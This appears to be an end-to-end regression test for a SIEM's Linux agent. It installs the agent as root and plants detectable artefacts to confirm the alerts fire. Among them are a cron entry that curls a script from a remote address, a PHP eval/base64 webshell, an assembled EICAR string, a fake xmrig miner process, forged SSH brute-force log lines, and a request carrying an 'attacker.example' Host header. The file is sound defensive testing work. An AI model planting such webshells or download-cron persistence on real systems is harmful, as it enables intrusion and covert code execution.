/** ExSIEM — release regression test. */
/**
 * The Linux agent, installed the way an administrator installs it, with every
 * Linux feature switched on from the console, against a running server — and
 * each feature made to fire on this host and read back from the SIEM.
 *
 * tests/ubuntu-agent-end-to-end.test.ts covers enrolment, query packs, a SOAR
 * kill, the AI investigator and host isolation. This lane covers the rest:
 *
 *   1. the console creates the agent and switches its Linux features on;
 *   2. the server's Linux installer (GET /api/agents/:id/installer?os=linux)
 *      installs it under /opt/exsiem-agent — the SCA policy included — and it
 *      enrols (under systemd where the host has it; started directly where not);
 *   3. process telemetry: a process started here is reported with its command line;
 *   4. persistence: a cron.d entry and a systemd unit are reported (T1053.003, T1543.002);
 *   5. identity: a local account created here is reported (T1136.001);
 *   6. host firewall: an inbound allow rule added with iptables is reported
 *      (T1562.004) — with ufw installed and inactive, as on stock Ubuntu;
 *   7. cryptominer: a process carrying a miner's name and pool is reported (T1496);
 *   8. a tailed log file: failed SSH passwords are stored as authentication
 *      events, the agent's own detection calls the burst a brute force, and the
 *      server raises an alert;
 *   9. deception: the decoy port and the canary file raise critical alerts;
 *  10. threat scan on a fresh install: the built-in rules catch the EICAR test
 *      file and a PHP webshell dropped in a watched directory;
 *  11. active response: block_ip writes an iptables rule, unblock_ip removes it;
 *  12. rootcheck: a scan completes and a first run reports no SUID binary as
 *      "new" (a cut-off walk is said to be one, and compares nothing);
 *  13. SCA: the shipped Linux baseline is evaluated and its results arrive;
 *  14. inventory: the package list arrives whole and the server stores it;
 *  15. the agent console: the installed exsiem-console command reports the
 *      agent connected, contacts ExSIEM, hides the credential; the page answers
 *      on 127.0.0.1 only, and refuses no key and a foreign Host.
 *
 * Needs root, iptables and useradd. Everything it adds to the host — the cron
 * entry, the unit file, the account, the iptables rules, the install folder,
 * the exsiem-console command —
 * is removed on exit whatever happens.
 *
 * usage: DATABASE_URL=… npx tsx tests/linux-agent-features-end-to-end.test.ts <base-url> <email> <password>
 *        against a running dist/index.js.
 */
import { spawn, spawnSync, type ChildProcess } from "node:child_process";
import { appendFileSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import net from "node:net";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import pg from "pg";
import { freePort } from "./_free-port";

const [BASE, EMAIL, PASSWORD] = process.argv.slice(2).filter((a) => !a.startsWith("--"));
if (!BASE || !EMAIL || !PASSWORD || !process.env.DATABASE_URL) { console.log("usage: DATABASE_URL=… npx tsx tests/linux-agent-features-end-to-end.test.ts <base-url> <email> <password>"); process.exit(2); }
const REPO = join(dirname(fileURLToPath(import.meta.url)), "..");
const RUN = Date.now().toString(36);
const HOST = `linux-features-${RUN}`;
const STARTED = Date.now();
const INSTALL_DIR = "/opt/exsiem-agent";
let passed = 0, failed = 0;
const ok = (c: unknown, m: string) => { if (c) { passed++; console.log(`  ✓ ${m}`); } else { failed++; console.log(`  ✗ FAIL: ${m}`); } };
const note = (m: string) => console.log(`  · ${m}`);
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const sh = (c: string) => { const r = spawnSync("bash", ["-c", c], { encoding: "utf8" }); return { code: r.status, out: `${r.stdout ?? ""}${r.stderr ?? ""}`.trim() }; };
async function waitFor<T>(fn: () => Promise<T>, ms: number, every = 3000): Promise<T> {
  const t = Date.now(); let v = await fn();
  while (!v && Date.now() - t < ms) { await sleep(every); v = await fn(); }
  return v;
}
let cookie = "";
async function api(path: string, init: RequestInit & { json?: unknown } = {}) {
  const headers: Record<string, string> = { ...(init.headers as Record<string, string> ?? {}) };
  if (init.json !== undefined) headers["content-type"] = "application/json";
  if (cookie) headers["cookie"] = cookie;
  const res = await fetch(`${BASE}${path}`, { ...init, headers, body: init.json !== undefined ? JSON.stringify(init.json) : init.body });
  const sc = res.headers.getSetCookie?.() ?? [];
  if (sc.length) cookie = sc.map((c) => c.split(";")[0]).join("; ");
  const text = await res.text(); let json: any = null; try { json = JSON.parse(text); } catch { /* not JSON */ }
  return { status: res.status, json, text };
}
const db = new pg.Pool({ connectionString: process.env.DATABASE_URL });
let tenantId = "", agentId = "";
/**
 * This agent's events from `source` since the lane began whose message
 * contains `needle`, newest first. The needle is applied in SQL: on a busy
 * host process telemetry is hundreds of events a minute, and "the newest 50,
 * then look" missed the one asked for.
 */
async function events(source: string, needle = ""): Promise<Array<{ message: string; level: string; category: string }>> {
  return (await db.query(
    `SELECT message, level, category FROM security_logs WHERE tenant_id = $1 AND source_agent_id = $2 AND source = $3 AND timestamp >= $4 AND message ILIKE $5 ORDER BY timestamp DESC LIMIT 50`,
    [tenantId, agentId, source, new Date(STARTED - 60_000), `%${needle.replace(/[\\%_]/g, (c) => "\\" + c)}%`])).rows;
}
const eventWith = (source: string, needle: string, re: RegExp, ms: number) =>
  waitFor(async () => (await events(source, needle)).find((e) => re.test(e.message)) ?? null, ms);
/** Where the pipeline stands, printed once on the first check that fails. */
let diagnosed = false;
async function diagnose(what: string) {
  if (diagnosed) return;
  diagnosed = true;
  try {
    const r = await db.query(`SELECT source, count(*)::int AS n FROM security_logs WHERE tenant_id = $1 AND source_agent_id = $2 AND timestamp >= $3 GROUP BY 1 ORDER BY 2 DESC`, [tenantId, agentId, new Date(STARTED - 60_000)]);
    note(`at "${what}" this agent has sent: ${r.rows.map((x: any) => `${x.source}=${x.n}`).join(", ") || "nothing"}`);
  } catch (e: any) { note(`event count failed: ${e.message}`); }
  note(`auditctl -s: ${sh("auditctl -s 2>&1 | tr '\\n' ' '").out.slice(0, 200) || "(no output)"}; audit.log ${existsSync("/var/log/audit/audit.log") ? "exists" : "absent"}; ufw: ${sh("ufw status 2>&1 | head -1").out || "(none)"}`);
  if (hadSystemd) note(`agent journal: ${sh("journalctl -u exsiem-agent -n 60 --no-pager -o cat 2>&1").out.replace(/\s+/g, " ").slice(-2500)}`);
  try {
    for (const src of ["process-exec", "cryptominer"]) {
      const r = await db.query(`SELECT to_char(timestamp, 'HH24:MI:SS') AS t, left(message, 160) AS m FROM security_logs WHERE tenant_id = $1 AND source_agent_id = $2 AND source = $3 AND timestamp >= $4 ORDER BY timestamp DESC LIMIT 8`, [tenantId, agentId, src, new Date(STARTED - 60_000)]);
      note(`${src} events (newest first): ${r.rows.map((x: any) => `${x.t} ${x.m}`).join(" | ") || "none"}`);
    }
  } catch (e: any) { note(`event read failed: ${e.message}`); }
  note(`journal, those modules: ${sh("journalctl -u exsiem-agent --no-pager -o cat 2>&1 | grep -a -i -E 'process-exec|cryptominer|proctree|sync failed|baseline' | tail -15").out.replace(/\s+/g, " ").slice(0, 2500) || "(nothing)"}`);
  note(`the lane's processes now: ${sh("ps -eo pid,ppid,etimes,args | grep -E 'exsp|xmrig' | grep -v grep").out.replace(/\s+/g, " ").slice(0, 400) || "(none running)"}`);
  const g = await api(`/api/agents/${agentId}`).catch(() => null);
  note(`agent record: status ${g?.json?.status}, capabilities ${JSON.stringify(g?.json?.capabilities ?? g?.json?.cloudMetadata?.capabilities ?? null)?.slice(0, 300)}`);
}
const okd = async (c: unknown, m: string) => { ok(c, m); if (!c) await diagnose(m); };
const alertWith = (re: RegExp, ms: number) => waitFor(async () => (await db.query(
  `SELECT severity, title FROM alerts WHERE tenant_id = $1 AND created_at >= $2 ORDER BY created_at DESC LIMIT 200`, [tenantId, new Date(STARTED - 60_000)],
)).rows.find((a: any) => re.test(a.title)) ?? null, ms);

// ── What this lane adds to the host, removed on exit ────────────────────────
const work = mkdtempSync(join(tmpdir(), "exsiem-linux-features-"));
const FIM_DIR = join(work, "watched");
const APP_LOG = join(work, "app-auth.log");
const CANARY = join(work, "canary", "passwords.txt");
const CRON = `/etc/cron.d/exsiem-lane-${RUN}`;
const UNIT = `/etc/systemd/system/exsiem-lane-${RUN}.service`;
const USER = `exl${RUN.slice(-6)}`;
const FW_ADDR = "203.0.113.77";      // RFC 5737 documentation addresses
// Ports the kernel says are unused, so the lane can run beside another copy of
// itself (tests/tests-bind-ephemeral-ports.test.ts). FW_PORT is only named in a
// firewall rule; DECOY_PORT is where the agent listens.
const FW_PORT = await freePort();
const BLOCK_ADDR = "198.51.100.200";
const DECOY_PORT = await freePort();
const MINER = `/tmp/xmrig-${RUN}`;
let agentProc: ChildProcess | null = null;
let hadSystemd = false;
let savedRules = "";
function cleanup() {
  try { agentProc?.kill("SIGTERM"); } catch { /* gone */ }
  if (hadSystemd) sh("systemctl stop exsiem-agent; systemctl disable exsiem-agent; rm -f /etc/systemd/system/exsiem-agent.service; systemctl daemon-reload");
  sh(`pkill -f '${MINER}' ; pkill -f 'exsp${RUN}' ; pkill -f '${INSTALL_DIR}/exsiem-boot.js' ; userdel ${USER} 2>/dev/null; rm -f '${CRON}' '${UNIT}' '${MINER}' /usr/local/bin/exsiem-console; true`);
  if (savedRules) spawnSync("iptables-restore", { input: savedRules, encoding: "utf8" });
  rmSync(INSTALL_DIR, { recursive: true, force: true });
  rmSync(work, { recursive: true, force: true });
}
process.on("exit", cleanup);
process.on("SIGINT", () => process.exit(130));

try {
  console.log("\n0. this host");
  const root = process.getuid?.() === 0;
  const iptOk = sh("iptables -S").code === 0;
  ok(process.platform === "linux" && root && iptOk && sh("command -v useradd").code === 0, `Linux, root, iptables and useradd available (${process.platform}, uid ${process.getuid?.()}, iptables ${iptOk ? "ok" : "unavailable"})`);
  if (!root || !iptOk) throw new Error("this lane needs root and iptables");
  if (existsSync(INSTALL_DIR)) throw new Error(`${INSTALL_DIR} already exists — this lane installs there and removes it afterwards; refusing to touch an existing install`);
  savedRules = spawnSync("iptables-save", { encoding: "utf8" }).stdout ?? "";
  hadSystemd = sh("command -v systemctl && test -d /run/systemd/system").code === 0;
  note(hadSystemd ? "systemd manages this host: the installer starts the service" : "no systemd here: the installer installs the files and the lane starts the agent itself");
  mkdirSync(FIM_DIR, { recursive: true });
  writeFileSync(APP_LOG, "");

  const login = await api("/api/auth/login", { method: "POST", json: { email: EMAIL, password: PASSWORD } });
  ok(login.status === 200, `signed in (${login.status})`);
  const EULA_VERSION = /export const EULA_VERSION = "([^"]+)"/.exec(readFileSync(join(REPO, "client/src/components/EulaModal.tsx"), "utf8"))?.[1] ?? "2.0";
  await api("/api/auth/accept-eula", { method: "POST", json: { version: EULA_VERSION } }).catch(() => undefined);
  const me = await api("/api/auth/user");
  tenantId = me.json?.tenantId ?? me.json?.user?.tenantId ?? "";
  ok(!!tenantId, `tenant resolved (${tenantId})`);

  // ── 1. created and configured centrally ───────────────────────────────────
  console.log("\n1. the console creates the agent and switches its Linux features on");
  const ag = await api("/api/agents", { method: "POST", json: { name: HOST, type: "endpoint", hostname: HOST } });
  agentId = ag.json?.id;
  ok(ag.status === 201 && !!agentId, `POST /api/agents → ${ag.status}, id ${agentId}`);
  const config = {
    enableFim: true, enableFimRealtime: true, fimPaths: [FIM_DIR], fimIntervalSecs: 30,
    enableProcessExec: true, procExecPollSecs: 2,
    enablePersistence: true, persistPollSecs: 30,
    enableIdentity: true, identityPollSecs: 30,
    enableFirewallMonitor: true, fwMonPollSecs: 30,
    enableCryptominerMonitor: true, cryptoMonPollSecs: 30,
    enableThreatScan: true,
    enableRootcheck: true, rootcheckIntervalSecs: 300,
    enableSca: true, scaIntervalSecs: 300,
    inventoryIntervalSecs: 300,
    enableDecoy: true, decoyPorts: `${DECOY_PORT}=telnet`, decoyFiles: CANARY,
    enableActiveResponse: true, actionPollSecs: 10,
    logSources: [APP_LOG],
  };
  const cfg = await api(`/api/agents/${agentId}/config`, { method: "PATCH", json: config });
  ok(cfg.status < 300, `PATCH /api/agents/:id/config accepted the feature set (${cfg.status}${cfg.status >= 300 ? ` ${cfg.text.slice(0, 200)}` : ""})`);

  // ── 2. installed by the server's own installer ────────────────────────────
  console.log("\n2. the server's Linux installer installs it and it enrols");
  const dl = await api(`/api/agents/${agentId}/installer?os=linux`);
  ok(dl.status === 200 && /^#!\/(usr\/bin\/env (ba)?sh|bin\/(ba)?sh)\b/.test(dl.text), `GET /api/agents/:id/installer?os=linux → ${dl.status}, ${dl.text.length} bytes`);
  const script = join(work, "install.sh");
  writeFileSync(script, dl.text, { mode: 0o700 });
  const inst = sh(`bash '${script}' 2>&1`);
  ok(existsSync(join(INSTALL_DIR, "exsiem-agent.js")) && existsSync(join(INSTALL_DIR, "exsiem-boot.js")),
    `the installer put the agent in ${INSTALL_DIR} (exit ${inst.code}): ${inst.out.split("\n").filter(Boolean).slice(-3).join(" / ").slice(0, 300)}`);
  ok(existsSync(join(INSTALL_DIR, "sca-policies", "linux-baseline.json")), "…with the Linux SCA baseline policy beside it");
  if (!hadSystemd) {
    const nodeBin = existsSync(join(INSTALL_DIR, "node", "bin", "node")) ? join(INSTALL_DIR, "node", "bin", "node") : process.execPath;
    agentProc = spawn(nodeBin, [join(INSTALL_DIR, "exsiem-boot.js")], { cwd: INSTALL_DIR, stdio: ["ignore", "pipe", "pipe"], env: { ...process.env, AGENT_HOSTNAME: HOST, EXSIEM_SELFUPDATE: "0" } });
    const out: string[] = [];
    agentProc.stdout!.on("data", (b) => out.push(String(b))); agentProc.stderr!.on("data", (b) => out.push(String(b)));
    process.on("exit", () => { if (failed) note(`agent output tail: ${out.join("").slice(-1500).replace(/\s+/g, " ")}`); });
  }
  const rec = await waitFor(async () => {
    const g = await api(`/api/agents/${agentId}`);
    return g.status < 300 && /^(online|active)$/.test(g.json?.status ?? "") ? g.json : null;
  }, 120000);
  ok(!!rec, `the agent is online (status ${rec?.status ?? "never online"})`);
  // A first cycle for the collectors: decoy listener bound, baselines taken.
  await sleep(45000);

  // ── 3. process telemetry ──────────────────────────────────────────────────
  console.log("\n3. a process started here is reported with its command line");
  // A renamed copy of node, which runs whatever it is called. Not of
  // /bin/sleep: on Ubuntu 26.04 that is the uutils multicall binary, which
  // picks the tool by its own name, so a renamed copy exits at once — before
  // any monitor sees it — and the agent was blamed for missing it.
  const victim = join(work, `exsp${RUN}`);
  const marker = `0.${String(STARTED).slice(-6)}`;
  const idle = `-e 'setTimeout(() => {}, 300000)'`;
  sh(`cp '${process.execPath}' '${victim}' && ('${victim}' ${idle} 300 ${marker} >/dev/null 2>&1 &)`);
  ok(!!sh(`pgrep -f 'exsp${RUN}'`).out, `the process is running (${sh(`pgrep -f 'exsp${RUN}'`).out || "it is not"})`);
  const pe = await eventWith("process-exec", `exsp${RUN}`, new RegExp(`exsp${RUN}`), 60000);
  await okd(!!pe && pe.message.includes(`300 ${marker}`), `exec reported with its arguments: ${pe?.message.slice(0, 160) ?? "(none)"}`);

  // ── 4. persistence ────────────────────────────────────────────────────────
  console.log("\n4. a cron.d entry and a systemd unit are reported");
  writeFileSync(CRON, `*/5 * * * * root /usr/bin/curl -fsS http://203.0.113.5/u.sh -o /tmp/u.sh\n`);
  mkdirSync("/etc/systemd/system", { recursive: true });
  writeFileSync(UNIT, `[Unit]\nDescription=lane\n[Service]\nExecStart=/tmp/exsiem-lane-${RUN}-svc\n[Install]\nWantedBy=multi-user.target\n`);
  const pc = await eventWith("persistence", `cron exsiem-lane-${RUN}`, new RegExp(`\\bcron exsiem-lane-${RUN}\\b`), 120000);
  await okd(!!pc && /T1053\.003/.test(pc.message), `the cron entry is reported as T1053.003: ${pc?.message.slice(0, 170) ?? "(none)"}`);
  const pu = await eventWith("persistence", `exsiem-lane-${RUN}.service`, new RegExp(`exsiem-lane-${RUN}\\.service`), 60000);
  await okd(!!pu && /T1543\.002/.test(pu.message), `the systemd unit is reported as T1543.002: ${pu?.message.slice(0, 170) ?? "(none)"}`);

  // ── 5. identity ───────────────────────────────────────────────────────────
  console.log("\n5. a local account created here is reported");
  const ua = sh(`useradd -M -s /bin/sh ${USER}`);
  ok(ua.code === 0, `useradd ${USER} (${ua.code})`);
  const id5 = await eventWith("identity", `local-user ${USER}`, new RegExp(`local-user ${USER}\\b`), 120000);
  await okd(!!id5 && /T1136\.001/.test(id5.message), `the new account is reported as T1136.001: ${id5?.message.slice(0, 170) ?? "(none)"}`);

  // ── 6. host firewall ──────────────────────────────────────────────────────
  // What the monitor watches: the firewall on or off, and inbound ALLOW rules
  // (a new one may expose a listener). On an Ubuntu host ufw is installed and
  // inactive, and iptables is the firewall in force.
  console.log("\n6. an inbound allow rule added with iptables is reported");
  ok(sh(`iptables -I INPUT -p tcp -s ${FW_ADDR} --dport ${FW_PORT} -j ACCEPT`).code === 0, `a rule allowing tcp/${FW_PORT} from ${FW_ADDR} is added`);
  const fw = await eventWith("firewall", `tcp/${FW_PORT}`, /inbound allow rule added/, 120000);
  await okd(!!fw && /^warn/.test(fw.level) && /T1562\.004/.test(fw.message), `reported as a new inbound allow rule, T1562.004: ${fw ? `[${fw.level}] ${fw.message.slice(0, 170)}` : "(none)"}`);

  // ── 7. cryptominer ────────────────────────────────────────────────────────
  console.log("\n7. a process carrying a miner's name and pool is reported");
  sh(`cp '${process.execPath}' '${MINER}' && (exec -a "${MINER} --donate-level 1 -o stratum+tcp://pool.example:3333" '${MINER}' ${idle} >/dev/null 2>&1 &)`);
  ok(!!sh(`pgrep -f 'xmrig-${RUN}'`).out, "the miner-named process is running");
  const cm = await eventWith("cryptominer", `xmrig-${RUN}`, /xmrig/, 120000);
  await okd(!!cm && /T1496/.test(cm.message), `reported as T1496: ${cm?.message.slice(0, 170) ?? "(none)"}`);

  // ── 8. a tailed log file ──────────────────────────────────────────────────
  console.log("\n8. failed SSH passwords in a tailed log file: stored, detected, alerted");
  const stamp = new Date().toUTCString().slice(5, 25).replace(/^(\d+) (\w+) \d+/, "$2 $1");
  for (let i = 0; i < 6; i++) appendFileSync(APP_LOG, `${stamp} ${HOST} sshd[${7100 + i}]: Failed password for root from 203.0.113.9 port ${52000 + i} ssh2\n`);
  const auth = await waitFor(async () => { const r = await db.query(
    `SELECT count(*)::int AS n FROM security_logs WHERE tenant_id = $1 AND source_agent_id = $2 AND category = 'authentication' AND message LIKE 'Failed password for root from 203.0.113.9%' AND timestamp >= $3`,
    [tenantId, agentId, new Date(STARTED - 60_000)]); return r.rows[0].n >= 6 ? r.rows[0].n : null; }, 90000);
  ok(auth === 6, `all six lines stored as authentication events (${auth ?? "fewer than six"})`);
  const bf = await eventWith("pre-detection", "brute-force", /SSH brute-force/i, 60000);
  ok(!!bf, `the agent's own detection called it a brute force: ${bf?.message.slice(0, 150) ?? "(none)"}`);
  const bfa = await alertWith(/Brute Force|brute-force/i, 90000);
  ok(!!bfa, `…and the server raised an alert (${bfa ? `${bfa.severity}: ${bfa.title}` : "none"})`);

  // ── 9. deception ──────────────────────────────────────────────────────────
  console.log("\n9. the decoy port and the canary file");
  const banner = await new Promise<string>((resolve) => {
    const s = net.createConnection({ host: "127.0.0.1", port: DECOY_PORT }); let got = "";
    s.on("data", (d) => { got += d; }); s.on("error", () => resolve("(refused)"));
    setTimeout(() => { s.destroy(); resolve(got || "(connected, no banner)"); }, 2500);
  });
  ok(banner !== "(refused)", `the decoy listener on ${DECOY_PORT} accepted a connection (${banner.trim().slice(0, 40)})`);
  const dhit = await alertWith(new RegExp(`Honeypot triggered: decoy-telnet-${DECOY_PORT}`), 90000);
  ok(dhit?.severity === "critical", `…a critical deception alert (${dhit ? `${dhit.severity}: ${dhit.title}` : "none"})`);
  const planted = await waitFor(async () => existsSync(CANARY), 60000, 2000);
  ok(planted, `the canary file was planted at ${CANARY}`);
  if (planted) appendFileSync(CANARY, "\nopened\n");
  const chit = await eventWith("decoy", "Canary file", /Canary file .* was (modified|accessed|read)/, 90000);
  ok(!!chit && chit.level === "error", `touching the canary is a deception event: ${chit?.message.slice(0, 150) ?? "(none)"}`);

  // ── 10. threat scan on a fresh install ────────────────────────────────────
  console.log("\n10. threat scan with no tenant rules: the built-in rules catch EICAR and a webshell");
  // Assembled here so this file never carries the test string whole.
  const eicar = ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].join("");
  writeFileSync(join(FIM_DIR, `eicar-${RUN}.com`), eicar);
  writeFileSync(join(FIM_DIR, `upload-${RUN}.php`), `<?php if (isset($_POST['c'])) { @eval(base64_decode($_POST['c'])); } ?>\n`);
  writeFileSync(join(FIM_DIR, `form-${RUN}.php`), `<?php echo htmlspecialchars($_POST['name'] ?? '', ENT_QUOTES); ?>\n`);
  const te = await eventWith("threat-scan", `eicar-${RUN}`, /EICAR/, 120000);
  ok(!!te, `the EICAR file is a threat-scan finding: ${te?.message.slice(0, 160) ?? "(none)"}`);
  const tw = await eventWith("threat-scan", `upload-${RUN}.php`, /webshell/i, 60000);
  ok(!!tw && /webshell/i.test(tw.message) && tw.level === "error", `the webshell is a critical finding: ${tw ? `[${tw.level}] ${tw.message.slice(0, 150)}` : "(none)"}`);
  const tf = (await events("threat-scan", `form-${RUN}.php`))[0];
  ok(!tf, `an ordinary form handler is not (${tf?.message.slice(0, 120) ?? "no finding"})`);

  // ── 11. active response ───────────────────────────────────────────────────
  console.log("\n11. block_ip writes an iptables rule, unblock_ip removes it");
  const bi = await api(`/api/agents/${agentId}/actions`, { method: "POST", json: { actionType: "block_ip", params: { ip: BLOCK_ADDR }, reason: "linux features lane" } });
  ok(bi.status === 201, `block_ip queued (${bi.status}${bi.status !== 201 ? ` ${bi.text.slice(0, 160)}` : ""})`);
  const blocked = await waitFor(async () => sh(`iptables -S | grep -F '${BLOCK_ADDR}'`).out || null, 60000, 2000);
  ok(!!blocked && /DROP|REJECT/.test(blocked), `the rule is in iptables (${blocked?.split("\n")[0] ?? "absent"})`);
  const ub = await api(`/api/agents/${agentId}/actions`, { method: "POST", json: { actionType: "unblock_ip", params: { ip: BLOCK_ADDR }, reason: "linux features lane" } });
  ok(ub.status === 201, `unblock_ip queued (${ub.status})`);
  const gone = await waitFor(async () => !sh(`iptables -S | grep -F '${BLOCK_ADDR}'`).out, 60000, 2000);
  ok(gone, "…and the rule is gone again");

  // ── 12–14: the scheduled scans (first runs start 1–5 minutes after boot) ──
  console.log("\n12. rootcheck: a scan completes; a first run calls nothing \"new\"");
  const rc = await eventWith("rootcheck", "scan complete", /Rootcheck scan complete/, 8 * 60000);
  ok(!!rc, `a scan completed: ${rc?.message.slice(0, 200) ?? "(none)"}`);
  if (rc) {
    const established = /SUID baseline established/.test(rc.message), cut = /SUID walk did not finish/.test(rc.message);
    ok((established && /suid-new 0\b/.test(rc.message)) || cut, `…the first scan established the SUID baseline or said its walk was cut — never "new" SUID binaries (${established ? "established" : cut ? "cut" : "neither"})`);
  }

  console.log("\n13. SCA: the shipped Linux baseline is evaluated");
  const sca = await waitFor(async () => (await db.query(
    `SELECT message FROM security_logs WHERE tenant_id = $1 AND source_agent_id = $2 AND source = 'compliance-sca' AND timestamp >= $3 ORDER BY timestamp DESC LIMIT 1`,
    [tenantId, agentId, new Date(STARTED - 60_000)])).rows[0]?.message ?? null, 8 * 60000, 5000);
  ok(!!sca && !/not found/i.test(sca), `SCA results arrived: ${sca?.slice(0, 180) ?? "(none)"}`);

  console.log("\n14. inventory: the package list arrives whole and is stored");
  const asset = await waitFor(async () => (await db.query(
    `SELECT metadata FROM network_assets WHERE tenant_id = $1 AND lower(hostname) = lower($2) AND jsonb_array_length(coalesce(metadata->'packages','[]'::jsonb)) > 0`, [tenantId, HOST],
  )).rows[0]?.metadata ?? null, 8 * 60000, 5000);
  ok(!!asset && asset.packages.length > 20, `the server stored ${asset?.packages?.length ?? 0} packages for ${HOST}`);
  ok(asset?.packagesComplete !== false, `…as a complete list (packagesComplete ${asset?.packagesComplete})`);

  // ── 15. the agent console ────────────────────────────────────────────────
  console.log("\n15. the agent console: the installed command, the page, the tools");
  const CON = "/usr/local/bin/exsiem-console";
  ok(existsSync(CON) && (statSync(CON).mode & 0o777) === 0o755, `the installer wrote ${CON}`);
  const cjson = join(INSTALL_DIR, "console.json");
  ok(existsSync(cjson) && (statSync(cjson).mode & 0o777) === 0o600, `console.json is beside agent-config.json, root only (${existsSync(cjson) ? (statSync(cjson).mode & 0o777).toString(8) : "absent"})`);
  const cst = sh(`${CON} status`);
  ok(cst.code === 0 && /CONNECTED/.test(cst.out) && /ProcExec\s+enabled/.test(cst.out) && /Firewall|Rootcheck/.test(cst.out), `\`exsiem-console status\`: ${cst.out.split("\n").slice(0, 2).join(" / ").slice(0, 200)}`);
  const ctest = sh(`${CON} test`);
  ok(ctest.code === 0 && /^OK/.test(ctest.out) && /answered the heartbeat/.test(ctest.out), `\`exsiem-console test\`: ${ctest.out.replace(/\s+/g, " ").slice(0, 200)}`);
  const cset = sh(`${CON} settings`);
  ok(/enableProcessExec\s+ExSIEM\s+true/.test(cset.out) && /(apiKey|enrollToken)\s+\S+\s+\(set\)/.test(cset.out), "`exsiem-console settings`: the pushed settings say ExSIEM, the credential shows only as (set)");
  const cfgText = readFileSync(join(INSTALL_DIR, "agent-config.json"), "utf8");
  const cred = String((JSON.parse(cfgText).apiKey ?? JSON.parse(cfgText).enrollToken) || "");
  const clog = sh(`${CON} logs 1000`);
  ok(/Registered with ExSIEM/.test(clog.out) && cred.length > 8 && !clog.out.includes(cred) && !cset.out.includes(cred), "`exsiem-console logs` holds the agent's log, never its credential");
  const st = JSON.parse(readFileSync(cjson, "utf8"));
  const page = sh(`curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:${st.port}/`);
  const noKey = sh(`curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:${st.port}/api/overview`);
  const rebind = sh(`curl -s -o /dev/null -w '%{http_code}' -H 'Host: attacker.example' -H 'Authorization: Bearer ${st.token}' http://127.0.0.1:${st.port}/api/overview`);
  ok(page.out === "200" && noKey.out === "401" && rebind.out === "421", `the page loads (${page.out}); the API refuses no key (${noKey.out}) and a foreign Host (${rebind.out})`);
  const lsn = sh(`ss -ltnH 'sport = :${st.port}'`);
  // ss -ltnH: State Recv-Q Send-Q Local:Port Peer:Port — only the local column
  // counts (the peer column of a listener reads 0.0.0.0:*).
  const locals = lsn.out.split("\n").filter(Boolean).map((l) => l.trim().split(/\s+/)[3] ?? "");
  ok(locals.length > 0 && locals.every((a) => a.startsWith("127.0.0.1:")), `it listens on 127.0.0.1 only (${locals.join(", ") || "not listed"})`);
} catch (e: any) {
  ok(false, `the lane stopped: ${e?.message ?? e}`);
} finally {
  await db.end().catch(() => undefined);
}
console.log(`\n${failed ? "✗" : "✓"} linux-agent-features-end-to-end: ${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
